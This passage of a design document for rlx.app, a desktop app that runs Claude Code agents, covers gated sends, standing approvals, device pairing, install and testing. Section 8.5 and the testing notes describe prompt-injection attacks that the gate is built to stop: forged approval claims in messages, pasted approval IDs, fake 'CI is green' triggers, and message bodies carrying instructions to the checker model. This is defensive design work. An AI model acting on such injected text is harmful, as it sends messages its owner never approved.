  - **a `SendExecutor` whose call may have run is never retried:** the core asks rlxd whether its call returned, and only if rlxd doesn't know does it go to needs-you ("this may have sent; check first");
  - a Task stopped by a call denied while the app was down (`unreachable`) goes to needs-you with **Retry**, which resumes it.
- **Background:** closing the window keeps the app in the menu bar or tray, with a badge and **Quit**, so its jobs keep firing; launch at login is opt-in. "App absent" means the user quit it.
- **Job ownership once rlxd's scheduler ships.** The app owns job definitions (SQLite is the source of truth, pushed to rlxd idempotently by job ID); rlxd owns firing and run records, which the core mirrors through `runs()` and `attach()`.
- **Jobs fire only while the app is connected.** App-owned scheduled jobs fire only while an app gate client is connected to rlxd. With no app, rlxd records `job.skipped {reason: app_absent}` instead of firing, and applies the job's `catch_up` policy when the app reconnects:
  - `once` fires the job once;
  - `skip` waits for the next scheduled time.

  rlxd never fires a run that would be denied wholesale. The gate still sees every call, reads included, and fails closed; writes always need the live app (§8.1).

## 7. Personal agent and sign-off

Onboarding asks for the agent's name (any, 1–32 characters) and the owner's display name; both go into each run's `--append-system-prompt` (E2). The URL lives in one constant, exposed to the UI by a command; a CI grep over the source trees (`src/`, `src-tauri/`) fails if it appears anywhere else:

```rust
pub const APP_HOMEPAGE_URL: &str = "https://github.com/AISquare-Studio/rlxapp"; // until a homepage exists
```

The model never writes the sign-off: the core appends it, with the send adapter's body path and format (§4), when it creates a Draft. With agent "Nova" and owner "Alex":

| Target | Rendered |
|---|---|
| Slack mrkdwn | `— Nova, Alex's <https://github.com/AISquare-Studio/rlxapp\|AI Agent>` |
| Gmail HTML part | `<p>— Nova, Alex's <a href="https://github.com/AISquare-Studio/rlxapp">AI Agent</a></p>` |

Plain-text parts put the URL in parentheses, names are escaped per target, and multipart email gets the sign-off in both parts. The send-time check verifies it, and an owner edit that removes it gets it back.

## 8. Send safety

### 8.1 One gate, one path

**Three modes** (owner decision): **Draft** (the default: the owner approves every send), **Standing approval** (a confirmed approval plus the send-time check, §8.2 and §8.3) and **Auto** (opt-in per connector: a 10 s hold with Undo). All three share one gate and one path.

**The gate sees every call.** Claude Code pre-allows anything in `--allowedTools` (E2) or the user's `permissions.allow`, past any permission prompt. So, as in the rlx 0.11.0 handoff:
- `--allowedTools` is never passed, and `--setting-sources project` keeps user settings out;
- ask F's PreToolUse hook (matcher `*`) is the gate: it runs before the permission check (per Claude Code's hook docs; unconfirmed here) and asks the app about every call;
- the permission mode is pinned to `dontAsk`, so a call no hook allowed is denied, never prompted (unconfirmed here). `--permission-prompts host` is an alternative route the handoff's first probe compares, not a second layer.

The gate allows only what the run's policy allows and denies the rest:
- a refresh's read tools, where "read" means `readOnlyHint` or the shipped table (§4);
- a `Watch` or `SendExecutor` run's one pinned call;
- reads and Drafts for a Task;
- nothing for `Check`, `ParseInstruction` and `WidgetAuthor`.

**The gate fails closed.** A call with no app gate client connected, or unanswered in time, is denied, reads included. So writes always need the live app, and scheduled jobs fire only while it is connected (§6). A test asserts a tool-less run's connector call is denied.

**One path: every send becomes a Draft,** an Inbox object holding the connector, tool, exact tool input (`payload`), origin and status. The original call is denied with "saved as draft; do not retry". Drafts have their own lifecycle: `pending` → `approved` → `held` (Auto only) → `sending` → `sent` or `failed`, or `discarded`.

```ts
type Draft = {
  id: string;
  origin: "task" | "approval" | "widget" | "dataJob";
  runId?: string; approvalId?: string;
  connector: string; tool: string;
  payload: object;            // the exact tool input, sign-off appended
  payloadHash: string;        // SHA-256 of RFC 8785 canonical JSON
  status: "pending" | "approved" | "held" | "sending" | "sent" | "failed" | "discarded";
};
```

**Who approves depends on origin and the connector's mode:**

| Draft origin | Connector in Draft mode (default) | Connector in Auto (opt-in) |
|---|---|---|
| `task`: a Task run's write call | The owner: Approve, Edit or Discard | A 10 s hold with **Undo**, then sent |
| `approval`: a run bound to an active standing approval | Code checks and model check (§8.3), else the owner | Same |
| `widget`: a widget's `draftSend` | The owner | The owner |
| `dataJob`: replies a refresh proposes as data | The owner | The owner |

Writes from `WidgetRefresh`, `Watch`, `Check`, `ParseInstruction` and `WidgetAuthor` runs are denied and logged, with no Draft. Auto is labelled risky, enabled per connector in a native dialog and rate-limited (10/hour/connector by default). Tools without a send adapter (§4) get neither standing approvals nor Auto.

**Who decides a send** (decided 2026-11-30; rlx's pending API `answer_roles`, and rlx #691 §6.3). A held draft and a write rlxd denied while the app was away both wait in "Pending on you" as approval items:
- Only a paired app device approves a send. That is the gate role: this app, or another device paired with the host, locally or over SSH. rlxd answers an Approve from the TUI, the CLI or Remote with `not_gate`, and the item stays open. Those surfaces say "Approve in rlx.app"; the app shows nothing new.
- Any surface may Discard. From the TUI, the CLI or Remote, a Discard is the person's `pending.dismiss`, and a dismissal never sends.
- The first decision wins: a later one gets `already_answered`. Every device shows the decision and who made it, from the item's `answered_device`, in one quiet line: "Approved on Desk PC", "Discarded in the terminal".
- The app records its own decision at the host first (`pending.answer`), and acts only on what the host returns. Before it sends an approved item, it claims the send with `pending.carry`. Only the first claim wins, so with several devices, and across relaunches, a send happens once. At launch, it carries what a paired device approved and nobody claimed.
- A window claims only what it can send: a draft it holds, or a denied write's drafted content. A draft held in another window is that window's to claim, so a window without it never wins the claim and sends nothing.
- The core checks `answered_device` again before it claims, against the host's paired devices (`gate.devices`, read with the list), failing closed: an Approve that names no paired app device never sends, nor reads as approved. A device unpaired since it decided counts as unpaired. A send that was claimed went out, so it reads "Approved on <device>" whatever the list says now.

**Sending.** A `SendExecutor` run whose only allowed call is the draft's tool gets the exact payload, and the gate allows only a call whose input hash matches. A mismatch is denied before anything runs, so it is retried once, then raises needs-you. **Undo:** the Auto hold, then **Delete** where the adapter names a delete tool (Slack's is unconfirmed).

### 8.2 Standing approvals: data model

```ts
type StandingApproval = {
  id: string;                         // "apr_…", minted only by the core
  status: "proposed" | "active" | "used" | "revoked";
  confirmedAt?: string;               // set only by the owner, through a native dialog (§5.3)
  instruction: { text: string; composerInputId: string };
  connector: string;
  tools: string[];
  destination: { id: string; label: string };   // exact ID + "#dev"; no wildcards
  recipients?: string[];              // exact, for email: to, cc and bcc together
  trigger: { kind: "now" } | { kind: "schedule"; cron: string }
         | { kind: "condition"; description: string; watch: WatchJob };
  content: { description: string; maxChars: number; allowBroadcast: false };
  expiry: { kind: "once" } | { kind: "untilRevoked" };   // "now" implies "once"
};
type WatchJob = {                     // no prompt: one pinned call per tick
  connector: string;
  tool: string;                       // a read tool
  input: object;                      // fixed; the gate allows only this exact input
  every: { minutes: number };
  match: { path: string; equals: string }[];  // read from that call's raw result; [] = text-based
};
```

**Lifecycle.** The owner types "when CI is green, post in #dev asking for approval". A tool-less `ParseInstruction` run, seeing only that text, proposes the fields as a card (*"Nova will post in #dev when CI on main is green, asking for approval to deploy. Once."*), confirmed in a native dialog. Edits revoke and re-propose; `once` approvals become `used` after sending; the Approvals tab lists and revokes them.

**Watches can't be steered.** A `WatchJob` has no prompt: each tick makes one pinned call, the gate allows only that input (hash-checked as for `SendExecutor`), and `match` reads that call's raw result, so content read later can't change which item is checked. Until rlxd can call a tool without a model turn (ask H), a `Watch` run is told to make only that call; that rlxd exposes raw tool results is unconfirmed.

### 8.3 Send-time check

1. **Code checks, the hard guarantee:** the approval is active, unexpired and bound to the run; connector, tool, destination ID and recipients match exactly through the send adapter; the body is within `maxChars`, has no broadcast mention and carries the sign-off.
2. **Model check, a second and injectable layer:** a tool-less, session-less `Check` run returns `{verdict, reason}` (`match`, `mismatch` or `unsure`) via `--json-schema` (E2), from the approval's description, the instruction and the outgoing body, quoted as data. The body may come from a run that read Slack or Gmail and carry injected text, so the check can only refuse what the code checks pass, never allow what they block.
3. **Decision:** send only if every code check passes and the verdict is `match`; anything else, errors and timeouts included, leaves a Draft with the reason.

### 8.4 Audit log

An append-only, hash-chained `audit` table (`prev_hash` per row), shown in Activity, exportable as JSONL, never leaving the machine. The chain is unkeyed: it reveals corruption and casual edits, not a rewrite by software running as the user. Rows hold time, actor, event (`draft.*`, `approval.*`, `check.*`, `send.*`, `mode.changed`), connector, destination, body hash, verdict and result.

### 8.5 Prompt injection

**Rule: connector content can never create, widen or satisfy an approval.**

- **Create.** Approvals come only from composer text (the UI tags its origin), parsed by a tool-less run and activated through the core's native dialog. The proposal API rejects runs that read connector data, and models never mint IDs.
- **Widen.** Approvals are immutable; destinations and recipients are exact IDs.
- **Satisfy.** The core binds a run to an approval when its trigger fires. "Pre-approved by Alex" or a pasted `apr_…` does nothing: the gate never reads message text, and destinations and recipients are checked in code. Widget and data-job Drafts always need the owner.
- **Triggers (proposed default).** A connector-sourced condition fires a standing send only on verified structured metadata (sender identity, channel, status fields) from the pinned call's raw result, compared in code, never on message text. A text-based condition ("when Sam says it's green") yields a Draft, so a forged "CI is green" can't send. Owner question 4.
- **The main window.** §5.3's rendering rules, the hash-checked **Approve** and native dialogs stop an HTML injection forging clicks.
- **Auto.** Injected text in a Task run could send to any destination the connector allows; hence opt-in, labelled, rate-limited, held and logged.
- **Tests.** CI runs an injection corpus against the gate on `FakeEngine`, including:
  - fake approval IDs and look-alike channels;
  - text-only triggers and steered watch queries;
  - writes from refresh runs;
  - a body carrying instructions to the checker;
  - HTML in connector text.

### 8.6 Unsigned pairing (weaker) and the signing release blocker

**Decided 2026-11-30 (option C):** until rlx.app is signed, rlxd pins an unsigned app build the weaker way, so the owner can dogfood now; signing comes before the first public build. rlxd's side is rlx #57 part 3; the app side runs on `FakeEngine` today, on that wire (`src/engine/types.ts`, `GateApi`).

**The pin, and where it applies.**
- An unsigned app in a user-writable install (the macOS drag-install into /Applications, the per-user NSIS install, the AppImage) is `unsigned_user`. rlxd pins it, at a pairing confirmed outside the app, to its executable hash (`pin {kind: cdhash | sha256, short}`), plus the per-device credential and the uid. It is labelled "unsigned (weaker)".
- One installed where only root or an administrator can write (.deb/.rpm, the per-machine MSI) is `unsigned_protected`, "unsigned (protected install)". rlxd checks its path, owner and mode and pairs it at once, with no pin and no re-pair on update.

**The flow.**
1. The app says `hello` with its credential.
2. Without one it calls `gate.pair`, which answers `pending {request_id, code, expires_at, device, trust, pin, re_pair, confirm: [device, host]}` for every `unsigned_user` approval.
3. The app shows the code and the ways, then waits with `gate.pair_wait {request_id}` on the same connection.
4. That resolves `paired`, or `not_gate` with a reason. `denied`, `expired`, `too_many_tries` and `not_the_requester` become calm "not paired" states, each with its own words and Ask again. Any other refusal (`self_confirm`, `wrong_code`, a request rlxd no longer knows) still fails closed, as "Nothing was paired", never "denied". `app_changed` re-pairs.
5. A signed rlxd answers an unsigned app `signature_required`.

Four conditions bind the pin:
1. **The confirm comes from outside the app being pinned.** In 0.11.0 there are two ways, and the app lists them as text:
   - **A confirm on an already-paired device.** The request reaches its Pending (`gate.pair.requested`) as `<device> wants to pair · unsigned (weaker)`, with Approve / Deny, answered with `gate.pair_answer` (no code).
     - It is owner-only and never assumed.
     - Only a paired app device's answer counts. The TUI, the CLI and Remote get `not_gate`, the device being paired gets `self_confirm`, and Deny pairs nothing.
   - **The user-run `rlxd gate approve <request_id>`** in an interactive terminal on the host. There the user enters the request's code (`XXXX-XXXX`; three tries, then `too_many_tries`).
     - The app shows the code and offers to copy the command, never the code. Showing it confirms nothing.
     - Each attempt has its own code: a new attempt voids the old one.

   rlxd's tray comes later. The app never draws a control that confirms its own pairing (`src/screens/Pairing.tsx`), and never lists its own request.
   - **DemoControls are preview-only.** A build on a real engine never passes `demo` to the window, so it draws no demo affordance; `src/screens/Pairing.test.tsx` sweeps every control of a window without it, for a new and an updated device, and finds nothing that confirms it. Even in the preview, the demo menus' outsiders act on another device's request only. The outside world's part on this device's own request (`PreviewOutside`) is never in the window's services: the browser checks reach it through an opt-in hook (`rlxPreviewOutside`, `src/main.tsx`).
2. **Any binary change re-pairs through the same confirm** (pinned installs). After an update, `hello` answers `app_changed` (`{device, pinned, now}`), so the old credential alone never moves the pin, and the app asks again (`re_pair: true`); devices paired before pins re-pair once. The app shows "rlx was updated · confirm it's still you" and stays read-only until confirmed: the core refuses every send, decision, claim, answer and message, and an Auto hold that ends meanwhile sends nothing.
   - **The send sink checks too.** An unpair or an update can land while a withdrawal or a claim is in flight, so the core checks the pairing again right before it tells the host it withdraws a draft, and the sink itself (`deliver`, `sendDraft`) sends nothing unless this device is paired. The fake host refuses the gate's withdrawal and claim from an app that lost the gate role, as rlxd does (`not_gate`).
   - Until the first `hello` answers, the window is read-only too and says "Checking this device…"; a first `hello` that fails is tried again.
3. **Signed builds refuse the hash pin.** When rlxd's signer is set at build (the Team ID / Windows publisher constants), it requires the signature and answers an unsigned app `signature_required`, so the pin can't linger into public builds. The app says "This build pairs by its signature" and offers no hash path.
4. **The label is "unsigned (weaker)" for a pinned `unsigned_user`, everywhere, and never dev mode.** That covers `rlxd gate devices`, Settings › Devices, the pairing state, the request on another device and the This-device line.
   - Settings › Devices shows one line per device: `<name> · signed`, `<name> · unsigned (weaker)`, `<name> · unsigned (protected install)` or `<name> · dev mode` (rlxd's `dev` trust).
   - Why sits behind a reveal and shows the pin, and Unpair is in the line's ⋯.

**Release blocker.** Signing (an Apple Developer ID and a Windows code-signing certificate) is a release blocker for the first public rlx.app build. Buying them is an owner step.

## 9. Modes proposal

**A (recommended): one app with progressive disclosure.** Everyone sees Home (widgets), Tasks, Inbox (drafts, needs-you), Activity and Settings; a Developer toggle adds Fleet, Boards, read-only Panes and **Open in terminal** (`rlx ui`, R2). Pros: one install, updater and codebase; reversible. Cons: developer features must stay out of the way.

**B (alternative): two editions from one codebase**, "rlx" and "rlx Dev": more focused, but double the artifacts and QA.

The shell implements A; the owner decides after seeing it.

## 10. Brand and themes

Owner decision, 2026-11-25: rlx's own `r\x` mark, no new logo.
- **The mark.** rlx's [docs/assets/rlx-logo.svg](https://github.com/AISquare-Studio/rlx/blob/c6b523c3/docs/assets/rlx-logo.svg): JetBrains Mono Medium glyphs as paths, fill #2F74F0, viewBox 1606×940, copied unchanged with its SIL OFL 1.1 attribution. Recolours change only the fill.
- **Where.** App icon (the mark on a #08090B tile; all icons from one 1024 px master via `tauri icon`), monochrome tray template, header, splash, about box, installers, favicon, README, sign-off link.
- **Themes.** Default "rlx" = the TUI's `RLX_THEME` ([theme.py:80](https://github.com/AISquare-Studio/rlx/blob/c6b523c3/src/aisquare/cli/ui/theme.py#L80)): primary #2F74F0 on #08090B, ground-coloured labels on blue. Plus a light variant, more themes and a user-picked accent, as CSS variables widgets get in `init` (§5.2).
- **Tests.** Every theme passes WCAG 4.5:1 for text and 3:1 for UI parts; icon, tray and header path data equal the SVG's; "rlx" tokens equal `RLX_THEME`.

## 11. Install and update

**The app.** Tauri's updater checks signed manifests on GitHub Releases and asks first: notarized `.dmg` (arm64 first), per-user NSIS `.exe` with the WebView2 bootstrapper, `.AppImage`/`.deb` (WebKitGTK 4.1). Local builds are `--bundles app` only (no DMG); DMGs and installers come from CI.

**The engine.** rlx (with rlxd) and Python are not bundled (the 25 MB budget); first run runs rlx's installer behind a progress view. Needs (ask B) against today:

| Need | Today |
|---|---|
| JSON-lines progress; no sudo prompt | Text output; `sudo` without `-n` ([install.sh:355-370](https://github.com/AISquare-Studio/rlx/blob/c6b523c3/install.sh#L355-L370)) |
| A pinned version | An unstamped copy fetches the latest release's script ([install.sh:560-568](https://github.com/AISquare-Studio/rlx/blob/c6b523c3/install.sh#L560-L568)) |
| `[serve]` by default | No extras ([install.sh:1494-1510](https://github.com/AISquare-Studio/rlx/blob/c6b523c3/install.sh#L1494-L1510), [pyproject.toml:110-123](https://github.com/AISquare-Studio/rlx/blob/c6b523c3/pyproject.toml#L110-L123)) |
| Native Windows (ask D) | `install.ps1` hands off to WSL2 ([install.ps1:13-21](https://github.com/AISquare-Studio/rlx/blob/c6b523c3/install.ps1#L13-L21)) |

rlx's installer also installs Claude Code from `CLAUDE_INSTALLER_URL` ([install.sh:61](https://github.com/AISquare-Studio/rlx/blob/c6b523c3/install.sh#L61)) when `wants_claude` holds ([:292-293](https://github.com/AISquare-Studio/rlx/blob/c6b523c3/install.sh#L292-L293)); Claude Code also has `claude install` and `claude update` (E8).

**Updates.** Claude Code updates itself. For rlx (ask E, answered from rlx's code), `rlx --json upgrade --yes` (`--yes` off a terminal, R5) refuses while an rlx UI, a Windows launcher or another program's `rlx` is present ([lifecycle.py:442-446](https://github.com/AISquare-Studio/rlx/blob/c6b523c3/src/aisquare/services/lifecycle.py#L442-L446)). Other rlx processes don't block it on macOS and Linux but run mixed old and new code until restarted ([:425-431](https://github.com/AISquare-Studio/rlx/blob/c6b523c3/src/aisquare/services/lifecycle.py#L425-L431)); on Windows they would likely fail the reinstall (inferred, unconfirmed).

So the app checks `rlx --json upgrade --check` (fields at [install.py:96-105](https://github.com/AISquare-Studio/rlx/blob/c6b523c3/src/aisquare/cli/install.py#L96-L105)), then stops, upgrades and restarts its rlx processes, rlxd included (ask K). Restarting rlxd ends Developer-mode PTYs, so it waits until none is live, or asks.

**Branches.** Feature PRs target the release train `rc/0.1.0`, which reaches `main` only on the owner's go; `main` otherwise holds only what GitHub reads there (guarded CI, CODEOWNERS, templates).

## 12. Platform matrix for v0

| | macOS | Windows | Linux |
|---|---|---|---|
| v0 bar | Polished; budgets enforced | Built, smoke-tested in CI | Same |
| Arch | arm64 | x64 | x64 |
| Webview | WKWebView | WebView2 | WebKitGTK 4.1 (**risk**) |
| Widget URL | `rlxwidget://localhost/…` | `http://rlxwidget.localhost/…` | None (no widget webview in v0) |
| Widgets in v0 | Agent-made after the §5.3 probe | Built-ins render only; agent-made off until the probe passes | Built-ins as React in main; agent-made off until placement works |
| Tray | Menu bar (template icon) | System tray | AppIndicator (GNOME needs an extension) |
| Engine | `FakeEngine`, then `RlxEngine` | Same; rlx's installer needs ask D | Same |
| Window chrome | Native traffic lights on the left, over the app's bar (`titleBarStyle` Overlay, hidden title) | No system bar (`decorations: false`); the app draws minimize, maximize and close on the right | As Windows, plus a 1 px frame (a compositor may give an undecorated window no shadow) |

**Window chrome** (owner brief, remote and multi-device §2). `tauri.conf.json` declares the main window with `create: false`; the setup hook builds it with its OS's chrome (`src-tauri/src/chrome.rs`), so no window paints the system bar first and the e2e overlay (which replaces the windows array) keeps it. The bar is a drag region: dragging moves the window, a double-click maximizes it, and dragging to a screen edge snaps it where the OS does. The edges resize through Tauri's own undecorated-window resizing (tauri-runtime-wry, Windows and Linux), so the app draws no resize handles. The bar stays above a dialog's scrim, so the window's buttons and drag region work while a dialog is open; its app controls are inert until it closes. The main webview alone holds the window permissions its bar needs (minimize, toggle maximize, close, start dragging). Windows 11's snap-layout flyout on hovering maximize needs the system's own button, so it isn't there.

**Sessions** (same brief, §3-4). A window shows one host's rlx: Local, or a host over SSH. Each host is its own engine and a core over that host's store, so the host's app settings (theme, layout, sign-off, send safety) and agents follow the session; this device's settings, its SSH profiles (never a password) and recent sessions stay in the window's `DeviceStore`. `SessionController` (`src/core/sessions.ts`) holds the session state and its Promise mutators; connecting checks the host key (TOFU confirm for a new or changed key), tries ssh-agent, keys and `~/.ssh/config` before asking for a password (every time; never stored), then maps rlx on the host to one of four outcomes: supported, unsupported (with "Upgrade on host" behind a confirm), installed but stopped (started, with progress, no error), or not found. The transport (`src-tauri/src/session.rs`) is shaped for russh: `SshTransport::connect(target, HostKeyPolicy)` runs the handshake and returns a `Connection` (`authenticate` with a zeroized `Secret` password, `exec`, `open_streamlocal`, `close`); `RemoteRlx` is rlx on the host over it (detect, start, upgrade, and the direct-streamlocal channel to rlxd's socket). known_hosts trust is keyed by host and port. Until then the UI runs on the fake (`src/core/fake/FakeSsh.ts`); nothing touches the network. The supported rlxd protocol range is in About and in `session.rs`.

## 13. Testing

- **UI:** a ui-tester agent drives the web UI on Vite with `FakeEngine`.
- **macOS native:** window, tray and menu checks capture only the app's window with `screencapture -l <windowid>` and drive menus with osascript; never full-screen captures.
- **Windows and Linux:** tauri-driver in CI, with screenshots as artifacts; on Windows the native end-to-end tests run the §5.3 isolation probe, and Linux is a CI smoke test. Every CI run launches, renders and quits.
- **Gate:** the §8.5 corpus; a tool-less run's connector call is denied; with no app gate client, a read call is denied and a due job records `job.skipped {reason: app_absent}` with no run; after reconnect, `catch_up: once` fires once and `skip` waits.
- **Every UI PR** carries a screenshot gallery.

## 14. Local storage and privacy

**Where data lives:** the OS app-data directory holds `rlxapp.db` (SQLite, WAL: runs, jobs, drafts, approvals, audit, widget registry, settings), `widgets/`, `transcripts/` (30 days by default) and rotated `logs/`.

**Privacy.** The app stores no credentials of its own. No telemetry or crash reporting by default; its only own traffic is the update check, which can be turned off.

**What leaves the app's folder.** Claude Code saves each session as `projects/<encoded working dir>/<session-id>.jsonl` under its config directory (E12) unless run with `--no-session-persistence`. Only Tasks persist, to resume; other runs pass the flag. Runs start in the app's own home, so those sessions share one folder. **Erase local data** deletes the app's data, that folder and rlxd's records of the app's runs, and says what stays:
- other Claude Code state outside that folder (unconfirmed);
- whatever claude.ai and the connected services keep server-side.

## 15. rlx dependency

**The split, rejected.** The survey's direct-`claude -p` simple mode was rejected on 2026-11-25: all agent work, in both modes, goes through rlx.

**The engine is rlxd** (owner decision, 2026-11-25): a long-running Rust daemon in rlx's Cargo workspace, shipped with rlx, with a client crate rlxapp depends on. It replaces tmux as process host (portable-pty, ConPTY on Windows), runs headless Claude Code emitting stream-json, takes hooks over a local socket, runs the user scheduler and pushes events to the TUI, rlxapp and Remote; Python stays the orchestration brain and TUI. rlx 0.11.0 carries rlxd, native Windows, the connector surface, a non-project home and asks A–D; rlx's `docs/plans/0.11.0-handoff.md` drafts the app contract.

**What rlxd wraps** (E2, E6, E7, E10, E11; connectors in §4):
- **Streaming.** `-p --output-format stream-json --verbose`. **`--verbose` is required**: without it, `claude` exits 1 with "When using --print, --output-format=stream-json requires --verbose" (E10). `--include-partial-messages` adds partial chunks; `--input-format stream-json` takes streaming input.
- **Tools and permissions.** `--tools` covers built-in tools only (E2, E6), `--strict-mcp-config` drops the connectors (E11), `--allowedTools` is never passed, and the permission mode and `--setting-sources` are pinned (§8.1).
- **Hooks and trust.** User hooks run headless when user settings load (E7); `-p` skips the trust dialog, so runs start in the app's own home directory.

**Gaps,** re-checked at `c6b523c3`; `FakeEngine` stands in until each closes:
1. No native Windows ([install.ps1:13-21](https://github.com/AISquare-Studio/rlx/blob/c6b523c3/install.ps1#L13-L21)).
2. tmux-only fleet, no headless runner (R2, [install.sh:1631](https://github.com/AISquare-Studio/rlx/blob/c6b523c3/install.sh#L1631)).
3. No connector surface (R4, [app.py:249](https://github.com/AISquare-Studio/rlx/blob/c6b523c3/src/aisquare/cli/app.py#L249)).
4. No user scheduler ([watcher.py:48-108](https://github.com/AISquare-Studio/rlx/blob/c6b523c3/src/aisquare/cli/watcher.py#L48-L108), R8).
5. No app-facing push: `serve` is MCP (R6); Remote is built for phones, with a password, devices and auto-off (R7).
6. Installer not built for unattended GUI use (§11).
7. Sign-in needs a TTY (§3).
8. No versioned contract: errors drop `message` ([common.py:1261-1269](https://github.com/AISquare-Studio/rlx/blob/c6b523c3/src/aisquare/cli/common.py#L1261-L1269)); `doctor --fix` prints to stdout ([root.py:160-162](https://github.com/AISquare-Studio/rlx/blob/c6b523c3/src/aisquare/cli/root.py#L160-L162)).
9. Output is screen capture ([tmux.py:10](https://github.com/AISquare-Studio/rlx/blob/c6b523c3/src/aisquare/core/tmux.py#L10)).
10. Bound to a project folder ([workspace.py:29](https://github.com/AISquare-Studio/rlx/blob/c6b523c3/src/aisquare/core/workspace.py#L29)).
11. Upgrade blocked while the UI runs ([install.py:100-101](https://github.com/AISquare-Studio/rlx/blob/c6b523c3/src/aisquare/cli/install.py#L100-L101), §11).

**Asks** from the survey: **A** a versioned JSON envelope (`schema_version`, `ok`, `data`, `error`) with published schemas; **B** a silent installer mode (§11); **C** a localhost event stream with token auth (rlxd's push); **D** native Windows for install, accounts, upgrade and doctor; **E** upgrade-while-running and the Keychain prompt, answered from code (§3, §11).

This doc adds:
- **F.** rlxd runs a PreToolUse hook (matcher `*`) that asks the app about every tool call, under `--permission-mode dontAsk`, and fails closed. **Send safety depends on this.**
- **G.** A non-TTY sign-in with JSON-lines steps (§3).
- **H.** Listing connectors with read/write annotations, and calling one read tool with a fixed input, both without a model turn (§4, §8.2).
- **I.** The run lifecycle: session IDs, cancel, run listing, attach from a sequence number, a `SendExecutor`'s outcome, and a protocol-version handshake (§2, §6).
- **J.** Runs name their connectors; rlxd holds stdin open and starts the first turn only once they are `connected`, else fails naming the rest (§4).
- **K.** Long-lived non-UI rlx processes, rlxd included, register so `upgrade` counts them (§11).

## 16. Open questions

**For the owner:**
1. Mode A or B (§9)?
2. Should Auto require a destination allowlist? Is 10 s the right hold?
3. Are `once` and `untilRevoked` enough expiry options?
4. Condition triggers (§8.5): fire standing sends only on structured metadata, text-based ones falling back to a Draft?
5. Gmail "today's meetings": from Gmail invites, or a Calendar connector?
6. Who holds the Apple and Windows signing certificates?

**For the hub:**
1. Asks F–K (F blocks send safety).
2. rlxd's event transport, auth and `schema_version` (ask C).
3. Where is the non-developer home? (User hooks stay out: `--setting-sources project`.)

**Follow-ups:** prove a Linux placement route for the widget webview (a GtkFixed parent or an upstream wry/Tauri change) in CI.

## 17. Traceability

| Brief bullet or owner decision | Section |
|---|---|
| Native on three OSes; runs rlx in the background | §2, §6, §11, §12 |
| No terminal needed; developers keep the TUI; Developer toggle | §3, §9, §16 |
| Sleek and light; Discord reference; Tauri 2, budgets, WebKitGTK | §1, §12 |
| Long-running tasks; closing keeps it in the tray | §6, §15 |
| Claude Code is the only auth | §3, §4 |
| Widgets: build once, extend automatically; generic and agent-made | §5 |
| Slack digest, Gmail (five sections), clock, timer, pomodoro | §5.6 |
| Named agent; sign-off with one homepage constant | §7 |
| Safe sends: three modes | §8 |
| rlx powers both modes; rlxd | §2, §15 |
| rlx's `r\x` mark and themes | §10 |
| Name, bundle ID, builds, merge model, testing | §1, §11, §13 |
| Real tmux panes in the app; never start or kill tmux | §19 |

## 18. Evidence log

All read-only: no sign-in or sign-out, no connector tool call, nothing sent.

| ID | Command or source | Showed |
|---|---|---|
| E1, E8 | `claude --version`; `claude install --help`, `claude update --help` | `2.1.332`; native install, self-update |
| E2 | `claude --help` | The flags cited above. `--tools`: "Built-in tools"; `--strict-mcp-config`: "Only use MCP servers from --mcp-config"; `--no-session-persistence`: "can't be resumed"; `--permission-mode` includes `manual`, `dontAsk`; `-p` skips the trust dialog; `--bare`: "OAuth and keychain are never read" |
| E3 | `claude auth login --help`, `claude auth status --help` | `--claudeai` default; `--json` |
| E4 | `claude auth status --json` (values redacted) | `loggedIn`, `authMethod: "claude.ai"`, `subscriptionType` |
| E5 | `claude mcp login --help` | "HTTP, SSE, or claude.ai connector"; `--no-browser` |
| E6 | `claude -p "Reply with the single word OK. Do not call any tools." --output-format stream-json --verbose --tools "" --no-session-persistence --permission-mode dontAsk --permission-prompts none --setting-sources project`, empty directory, stdin open | Both connectors `connected`, 67 tools, `apiKeySource: "none"` |
| E7 | E6 without `--setting-sources project` | First event `system/hook_started` |
| E9 | E6 with `</dev/null`; then with `(sleep 6) \|` | No servers, 0 tools; then one `connected`, one `pending`, 8 tools |
| E10 | E6 without `--verbose` | Exit 1: "When using --print, --output-format=stream-json requires --verbose" |
| E11 | E6 with `(sleep 6) \|` and `--strict-mcp-config` | No servers, 0 tools at all (one run) |
| E12 | Listing Claude Code's config directory (structure only) | `projects/<encoded working dir>/<session-id>.jsonl` |
| R1 | `rlx --version` | `rlx 0.10.1`; source read at `c6b523c3` |
| R2 | `rlx --help` | `login` (AISquare), `ui`, `fleet` ("each a tmux pane") |
| R3 | `rlx --json accounts list --help` | `--usage`, `--refresh` |
| R4 | `rlx --json connectors list` | `{"error":"not_implemented",…}`, exit 70 |
| R5 | `rlx upgrade --help` | `--yes` "required off a terminal" |
| R6 | `rlx serve --help` | MCP server, `--stdio`, `--port`, bearer token |
| R7 | `rlx remote --help`; `rlx remote serve --help` | Phone access, password, `regenerate-password`, devices; `--auto-off MINUTES`, ngrok |
| R8 | `rlx watch --help` | `--detach` "in a window of the fleet's tmux server" |
| T1 | wry 0.57.4, tauri-runtime-wry 2.12.5, tauri 2.12.7 sources (crates.io) | wry `src/lib.rs` :1029, :2642-2643 Windows injects init scripts into subframes; :1174 Linux iframe IPC reports the main frame's URL. `custom_protocol_workaround.rs:21-27` swaps `{scheme}://` for `http(s)://{scheme}.` (any host), only on the start URL (`webview2/mod.rs:628-633`); `webview2/mod.rs:1058-1060` serves only `http(s)://{scheme}.*`. `wkwebview/class/wry_web_view_delegate.rs:49-60`, `:98` and `webkitgtk/mod.rs:740-757` pass script messages from any frame to the IPC handler; `wkwebview/mod.rs:692-697` only `window.ipc` is main-frame-only. `wkwebview/navigation.rs:64-102`, `webkitgtk/mod.rs:563-590` handle every navigation; `webview2/mod.rs:790` only `NavigationStarting`; `:525-526`, `:1006` IPC on the top-level `WebMessageReceived`. `webkitgtk/mod.rs:342-344` no X11 data; `:698-702` GtkBox `pack_start` fills; `:978-997` `set_bounds` moves only X11 or GtkFixed children. tauri-runtime-wry `src/lib.rs` :379 `add_child` is a `WindowChild`; :5179-5182 built into the window's vbox; :5109 every webview gets an IPC handler. tauri `src/error.rs:166-167` bad invoke key rejected; `manager/webview.rs:164` main-frame-only flag; `scripts/ipc-protocol.js:61-66`, `:84` `postMessage` fallback; `webview/mod.rs:1978-1989` registered schemes are local; `:2080-2083` app commands ACL-checked only with a manifest or non-local origin; `:2082` channel-fetch exemption; `ipc/channel.rs:44-45`, `:496` per-webview queue; `ipc/authority.rs:477-478` webview or window label; `window/mod.rs:1224-1226` `add_child` needs `unstable`; `app.rs:2648` scheme handler sees the webview label |

## 19. Terminals

